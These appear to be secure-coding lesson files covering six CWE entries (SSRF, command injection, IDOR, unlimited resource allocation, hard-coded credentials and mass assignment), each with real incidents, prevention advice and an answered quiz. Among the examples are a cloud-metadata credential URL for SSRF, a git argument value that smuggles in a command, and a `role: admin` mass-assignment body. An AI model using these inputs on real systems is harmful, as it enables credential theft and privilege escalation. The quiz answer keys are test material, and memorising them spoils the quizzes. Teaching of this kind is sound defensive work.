name: Server-Side Request Forgery (SSRF)
short: Server-Side Request Forgery (SSRF)
category: Web & Requests
playground: ssrf

## Summary
The server fetches a URL the user supplied, for example for a link preview, a webhook or "import from URL". That makes the server a proxy that runs *inside* your network. The attacker can't reach `http://localhost:8080/admin` or `http://10.0.0.5:6379/` from the internet, but your server can, and it will happily fetch them if asked nicely. Example: the attacker submits `http://169.254.169.254/latest/meta-data/iam/security-credentials/` as their "profile picture URL", and the server fetches the cloud provider's metadata service and hands back temporary cloud credentials.

## Impact
Reading internal admin panels and databases, stealing cloud credentials from the metadata service, and scanning the internal network from the inside. Public analyses of the 2019 Capital One breach describe this pattern: a misconfigured web application firewall on AWS was tricked into requesting the metadata service, and the credentials it returned were used to download data on more than 100 million people. AWS later introduced IMDSv2, which requires a session token that a simple forwarded GET request can't obtain.

## Prevention
- Allow-list the hosts and schemes the feature actually needs; for "fetch any URL" features, allow only `http` and `https`.
- Resolve the hostname and reject private, loopback, link-local and metadata addresses, then connect to the exact IP you checked — otherwise DNS rebinding lets a name resolve to a public IP for the check and to `127.0.0.1` for the fetch.
- Disable redirects or re-validate every hop: a public URL can answer with a redirect to `http://169.254.169.254/`.
- Segment the network so the fetching service can't reach anything sensitive, and require IMDSv2 on AWS.

## Quiz
Q: A URL-preview feature rejects any URL whose host is `localhost` or `127.0.0.1`. Why isn't that enough?
- [ ] It is enough: other addresses aren't reachable from the server
- [ ] It is enough, as long as the check is case-insensitive
- [ ] Attackers can only get around it if the server runs in the cloud
- [x] The same target can be reached as `127.0.0.2`, `[::1]`, `2130706433`, an attacker's DNS name, or via a redirect
> A blocklist of strings loses to the many spellings of the same address: all of `127.0.0.0/8`, IPv6 loopback, decimal IPs, DNS names that resolve to internal IPs, and redirects. Internal networks exist outside the cloud too. Check the *resolved* IP against blocked ranges, or better, use an allow-list.

Q: What's the classic high-value SSRF target in cloud environments?
- [ ] The application's own public homepage
- [x] The instance metadata service at `169.254.169.254`, which can return credentials
- [ ] The cloud provider's public status page
> Fetching your own public pages gains the attacker nothing they couldn't get directly. The metadata service is only reachable from inside the instance and can hand out the instance's credentials, which may give access to storage buckets or the whole cloud account.

Q: The server resolves the hostname, checks the IP is public, then calls `fetch(url)`. How can an attacker still reach an internal service?
- [x] DNS rebinding: their domain returns a public IP for the check and `127.0.0.1` when `fetch` resolves it again
- [ ] By adding a port number to the URL
- [ ] By using `https` instead of `http`
> Checking and connecting are two separate DNS lookups, and the attacker controls the DNS answers, so they can change in between (with a very short TTL). Ports and schemes don't change which IP is contacted. The fix is to connect to the IP you validated, for example in the HTTP client's connect hook, or to route through an egress proxy that enforces the policy.

# CWE-77
order: 23
name: Improper Neutralization of Special Elements used in a Command ('Command Injection')
short: Command Injection
category: Injection

## Summary
The general form of command injection: input changes the meaning of a command sent to *any* interpreter, not just the OS shell. That includes a `git` or `ffmpeg` argument list, an SMTP conversation, and LDAP or Redis commands. The most common modern form is *argument injection*: you avoided the shell, but input that starts with `-` is read as an option.

## Impact
Depends on the interpreter: reading or writing files, tampering with data, or running code (e.g. `git` options like `--upload-pack`). In 2024, PHP-CGI on Windows (CVE-2024-4577) let attackers pass options to PHP by sending a soft hyphen that Windows converted into a real `-`. It reopened a 12-year-old bug (CVE-2012-1823) whose fix blocked `-` but not its lookalike.

## Prevention
- Pass data as separate, typed arguments — never by building a command string.
- Validate input against a strict allow-list format, and reject leading `-`.
- Use `--` to mark the end of options before user-provided values.
- Prefer native libraries over invoking external tools.

## Quiz
Q: `subprocess.run(["git", "clone", repo_url])` with `repo_url = "--upload-pack=touch /tmp/pwned"`. Vulnerable?
- [x] Yes — argument injection: the value is parsed as an option
- [ ] No — no shell is involved
> Avoiding the shell stops shell metacharacters, but `git` still parses its own options and will run whatever "upload-pack" program you name. Validate the URL and put `--` before it.

Q: How does CWE-77 relate to CWE-78?
- [x] CWE-78 (OS command injection) is a specific kind of CWE-77
- [ ] CWE-77 is a specific kind of CWE-78
- [ ] They're unrelated
> CWE-77 covers injection into any command interpreter. CWE-78 is the special case where that interpreter is the OS shell.

# CWE-639
order: 24
name: Authorization Bypass Through User-Controlled Key
short: IDOR (User-Controlled Key)
category: Access Control

## Summary
Also known as IDOR (Insecure Direct Object Reference): the user supplies an ID (`/invoices/1043`) and the server returns that record without checking it belongs to them.

## Impact
Horizontal privilege escalation — reading or modifying other users' records simply by changing a number.

## Prevention
- Scope every query by the current user/tenant (`WHERE id = ? AND owner_id = ?`).
- Check ownership/permission on every object access, including updates and deletes.
- Random UUIDs make guessing harder but are *not* an access control.

## Quiz
Q: Switching invoice IDs from integers to UUIDs fixes IDOR?
- [ ] Yes
- [x] No — it only makes IDs harder to guess; IDs leak, so ownership must still be checked
> Unpredictable IDs are defense in depth, not authorization.

Q: Which query is safe?
- [ ] `SELECT * FROM invoices WHERE id = ?`
- [x] `SELECT * FROM invoices WHERE id = ? AND owner_id = ?`
> Binding the current user's ID into the query enforces ownership at the data layer.

# CWE-770
order: 25
name: Allocation of Resources Without Limits or Throttling
short: Unlimited Resource Allocation
category: Info & Resources

## Summary
The application allocates memory, threads, file handles, connections or work based on user input with no upper bound or rate limit.

## Impact
Denial of service: memory exhaustion, thread starvation, huge bills on metered infrastructure, brute-force attacks enabled by missing throttling.

## Prevention
- Cap sizes: request body size, page size, upload size, number of items, string length.
- Rate-limit expensive or sensitive operations (login, password reset, search).
- Use bounded queues/pools and timeouts.
- Stream large data instead of loading it all into memory.

## Quiz
Q: `GET /items?limit=100000000` makes the server build a huge list. Fix?
- [x] Clamp `limit` to a maximum (e.g. 100) and paginate
- [ ] Add more RAM
> Every user-influenced size needs an upper bound.

Q: Which of these is also CWE-770?
- [x] A login endpoint with no rate limit, enabling unlimited password guessing
- [ ] Using HTTPS
> Missing throttling of a resource (attempts) is in scope too.

<!--
  Sources:
  https://cwe.mitre.org/data/definitions/798.html
  https://blog.gitguardian.com/the-state-of-secrets-sprawl-2025/
  https://techcrunch.com/2022/10/12/toyota-customer-email-addresses-exposed/
  https://www.cyberark.com/resources/threat-research/unpacking-the-uber-breach
  https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html
-->
# CWE-798
order: 26
name: Use of Hard-coded Credentials
short: Hard-coded Credentials
category: Credentials & Secrets

## Summary
A password, API key, private key or token is written directly into the source code, a config file that ships with it, or the compiled binary. Whoever can read the code can now use the credential, and that group is always larger than you think: every developer and contractor, every CI runner, every backup of the repo, everyone who pulls the Docker image, and anyone who runs `strings` on your binary. Git makes it worse, because deleting the line in a later commit leaves the secret in the history. Example: `DB_PASSWORD = "Sup3rS3cret!"` sits in `settings.py`, the repo is made public "just for a demo", and automated scanners (which watch every public GitHub push) find it within minutes. The second flavor is the *built-in* account: a device or app that ships with the same `admin`/`admin` login or support backdoor on every unit, which the owner can't change.

## Impact
The attacker logs in as your application, with whatever that credential can reach: the production database, the cloud account, the payment API. No exploit is needed, so nothing looks unusual in the logs. In 2022 Toyota disclosed that a contractor had pushed part of the T-Connect source code to a public GitHub repository in 2017, including an access key for a customer data server; it stayed exposed for almost five years and covered about 296,000 customer email addresses. Later that year, an attacker inside Uber's network found a PowerShell script on a file share with hard-coded admin credentials for Uber's privileged access management system, which handed over keys to much of the company. The scale is large: GitGuardian counted about 23.8 million new secrets pushed to public GitHub in 2024 alone, and found that most credentials leaked in 2022 were still valid more than two years later.

## Prevention
- Keep secrets out of code entirely: read them at runtime from environment variables or, better, a secrets manager (Vault, AWS/GCP/Azure secret stores, Kubernetes secrets with encryption at rest).
- Prefer credentials that don't exist on disk at all: cloud workload identity (IAM roles, managed identities, OIDC federation from CI) gives short-lived tokens with nothing to leak.
- Fail closed: if the secret isn't configured, refuse to start. Never fall back to a default like `"changeme"` or `"dev-secret"`.
- Run a secret scanner (gitleaks, trufflehog, GitHub secret scanning with push protection) as a pre-commit hook and in CI, and add `.env` files to `.gitignore`.
- When a secret leaks, **rotate it first**. Rewriting Git history is cleanup, not a fix: clones, forks and scanners already have the old copy.
- Never ship a shared default or "support" login in a product; generate a unique credential per install or force the owner to set one on first use.

## Quiz
Q: A developer notices an AWS key committed to a public repo an hour ago and deletes it in a new commit. Is the problem solved?
- [ ] Yes, the key is no longer in the code
- [ ] Yes, if they also force-push to rewrite the history
- [x] No: the key must be revoked and replaced, because it's still in the history and has likely already been copied
> Bots scan public pushes in near real time, and the key also lives on in forks, clones and caches. Rewriting history only hides it from future readers. The only fix is to treat the key as stolen: revoke it, issue a new one, and check the account's logs for use.

Q: Which is the best way to give a service running in the cloud access to a database password?
- [ ] Put it in `config.yaml` in a private repository
- [ ] Base64-encode it in the source so it doesn't look like a password
- [x] Load it at runtime from the platform's secrets manager, using the service's own workload identity
> Private repos leak too (and GitGuardian found hard-coded passwords are more common in private repos than public ones). Base64 is an encoding, not encryption; anyone can reverse it. A secrets manager keeps the value out of code, audits who reads it, and lets you rotate it without a redeploy.

Q: The app reads `JWT_SECRET` from the environment, with `"dev-secret"` as the fallback when it's unset. What's the risk?
- [x] If production forgets to set it, every token is signed with a secret that's printed in the source code
- [ ] None: production always sets environment variables
- [ ] Only that local development is less secure
> A default secret *is* a hard-coded secret, just one that hides until a deployment is misconfigured. Anyone who reads the code can then forge tokens for any user. The safe pattern is to crash at startup if the secret is missing.

Q: Why is compiling a password into a C binary not a way to hide it?
- [ ] It is; compiled code can't be read
- [x] String literals are stored as-is in the binary, so `strings app | less` shows them
- [ ] Only if the binary is built with debug symbols
> Compilers keep string constants intact in the data section. Simple XOR "obfuscation" doesn't help much either, because the code that decodes it ships in the same binary. Anything you give to users can be read by them.

<!--
  Sources:
  https://cwe.mitre.org/data/definitions/915.html
  https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/
  https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html
  https://github.blog/2012-03-04-public-key-security-vulnerability-and-mitigation/
  https://gist.github.com/peternixey/1978249
  https://www.tenable.com/security/research/tra-2025-09
  https://github.com/advisories/GHSA-rp28-mvq3-wf8j
-->
# CWE-915
order: 27
name: Improperly Controlled Modification of Dynamically-Determined Object Attributes
short: Mass Assignment
category: Access Control

## Summary
Also called *mass assignment*, *autobinding* or *object injection*. To save typing, the code copies every field of the incoming request onto a model object (`setattr` in a loop, `Object.assign(user, req.body)`, binding the request straight to a database entity) and saves it. The developer was thinking about the fields the form shows, such as name and bio. The attacker sends the fields the *model* has: `role`, `is_admin`, `email_verified`, `owner_id`, `balance`. Nothing in the request is technically malformed, so validation passes. Walk-through: the profile page sends `{"display_name": "Ann"}` to `PATCH /api/me`. The attacker replays it as `{"display_name": "Ann", "role": "admin"}`, the handler copies both keys, and the next page load shows the admin menu. Attackers find these hidden fields by reading API responses (which often return the whole object), JavaScript bundles, API docs, or simply guessing common names. OWASP's API Security Top 10 (2023) groups this with over-exposed response fields as API3, *Broken Object Property Level Authorization*: the user may edit the object, but not every property of it.

## Impact
Privilege escalation to admin, taking over other accounts (overwriting `email`, `password_reset_token` or `user_id`), moving records between tenants, skipping payment or approval steps (`paid: true`, `status: "approved"`), and changing prices or balances. The best-known case is from March 2012: Egor Homakov added a hidden `user_id` field to GitHub's public-key form. The Rails controller assigned it without question, his SSH key was attached to the Rails organization's account, and he pushed a commit to the `rails/rails` master branch to make the point. The incident pushed Rails to move to *strong parameters* (an explicit allowlist) by default. The bug class is still common: in 2025 Tenable reported CVE-2025-2304 in Camaleon CMS, where the password-change action passed parameters through Rails' `permit!` (which allows *everything*), so a logged-in user could add a `role` field and become administrator.

## Prevention
- Allowlist, don't blocklist: name the exact fields each endpoint may change (`pick`, strong parameters, a schema with unknown fields rejected). A blocklist of "dangerous" fields misses the next column someone adds.
- Bind requests to a dedicated input type (DTO, request model, schema), never directly to the database entity. Different actions get different DTOs: a user's "edit profile" is not an admin's "edit user".
- Set sensitive fields only from trusted sources in server code: `owner_id` from the session, `role` from an admin-only endpoint, `price` from the catalog.
- Reject or log unexpected fields instead of silently ignoring them; it makes probing visible and catches client bugs early.
- Don't return whole objects in responses either. Responses that list `is_admin` or `role` tell attackers exactly which fields to try.
- Test it: for each write endpoint, add a test that sends an extra privileged field and asserts it was not stored.

## Quiz
Q: `PATCH /api/me` runs `user.update(request.json)` and the UI only sends `display_name` and `bio`. Why is this vulnerable?
- [ ] It isn't, because the UI never sends other fields
- [x] The attacker controls the request, not the UI, so they can add `role`, `email_verified` or any other column and the update will copy it
- [ ] Only if the request isn't sent over HTTPS
> The browser form is a suggestion. Anyone can replay the request with curl or a proxy and add keys. The server has to decide which fields are writable.

Q: Which fix is most robust?
- [ ] Delete `role` and `is_admin` from the body before saving
- [x] Bind the body to a DTO that contains only `display_name` and `bio`, then copy those two onto the user
- [ ] Hide the admin fields from the API documentation
> A blocklist must be updated every time the model grows (next month someone adds `credit_limit`). With an allowlist, a new column is not writable until someone decides it should be. Hiding fields from the docs is not access control.

Q: An app returns `{"id": 7, "name": "Ann", "plan": "free", "trial_ends": "2026-01-01"}` from `GET /api/me`. Why does that matter for mass assignment?
- [x] It tells the attacker the internal field names to try in a write request, such as `"plan": "enterprise"`
- [ ] It doesn't; reads and writes are unrelated
- [ ] It's only a problem if the response is cached
> Attackers commonly copy field names from responses into `PATCH`/`PUT` bodies. Returning only what the client needs (a response DTO) removes the hints and limits data exposure. OWASP files both problems under API3:2023.

Q: In the 2012 GitHub incident, what was the mass-assigned field?
- [ ] `password`
- [x] `user_id` on the public-key form, which attached the attacker's SSH key to another account
- [ ] `is_admin`
> The key was saved with an attacker-chosen owner. Ownership fields (`user_id`, `owner_id`, `tenant_id`) are as dangerous as role flags, and they should always come from the session, never the request.
